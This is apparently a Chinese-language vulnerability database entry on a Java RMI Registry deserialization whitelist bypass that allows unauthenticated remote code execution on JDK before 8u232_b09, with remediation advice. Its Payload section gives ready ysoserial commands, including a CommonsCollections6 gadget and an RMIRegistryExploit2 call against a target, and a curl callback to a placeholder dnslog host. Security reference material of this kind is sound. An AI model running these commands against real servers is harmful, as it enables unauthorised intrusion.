---
title: Java RMI Registry 反序列化绕过漏洞
severity: critical
product: java
versions: "<JDK 8u232_b09"
keywords: JAVA-RMI-REGISTRY-BIND-DESERIALIZATION-BYPASS, rce, deserialization, rmi, 无需认证, Java RMI, RMI Registry, java
entry: 使用 ysoserial 的 RMIRegistryExploit2 或 RMIRegistryExploit3 发起攻
verified: false
sources: WgpSec AboutSecurity · Vuln/middleware/java/JAVA-RMI-REGISTRY-BIND-DESERIALIZATION-BYPASS.md
---

## 指纹

- Java RMI
- RMI Registry

## 漏洞描述

JDK 8u121 起 RMI Registry 实施了反序列化白名单限制。该漏洞通过白名单类中的可利用类绕过限制，继续实现 RCE。

## 影响版本

- JDK < 8u232_b09

## 前置条件

- 无需认证
- 可访问 RMI Registry 端口（默认 1099）

## 利用步骤

1. 使用 ysoserial 的 RMIRegistryExploit2 或 RMIRegistryExploit3 发起攻击
2. 使用 JRMPListener 配合绕过白名单

## Payload

```bash
# 启动 JRMPListener
java -cp ysoserial.jar ysoserial.exploit.JRMPListener 8888 CommonsCollections6 "curl your-dnslog-server"

# 发起攻击
java -cp ysoserial.jar ysoserial.exploit.RMIRegistryExploit2 <target_ip> 1099 jrmphost 8888
```

## 验证方法

```bash
# 检查命令是否执行
curl http://your-dnslog-server  # 检查 DNS 或 HTTP 请求
```

## 修复建议

1. 升级 JDK 至 8u232_b09+
2. 启用 RMI Registry 认证
3. 禁用不必要的 RMI 服务

## 参考

- 上游条目：WgpSec AboutSecurity `Vuln/middleware/java/JAVA-RMI-REGISTRY-BIND-DESERIALIZATION-BYPASS.md`
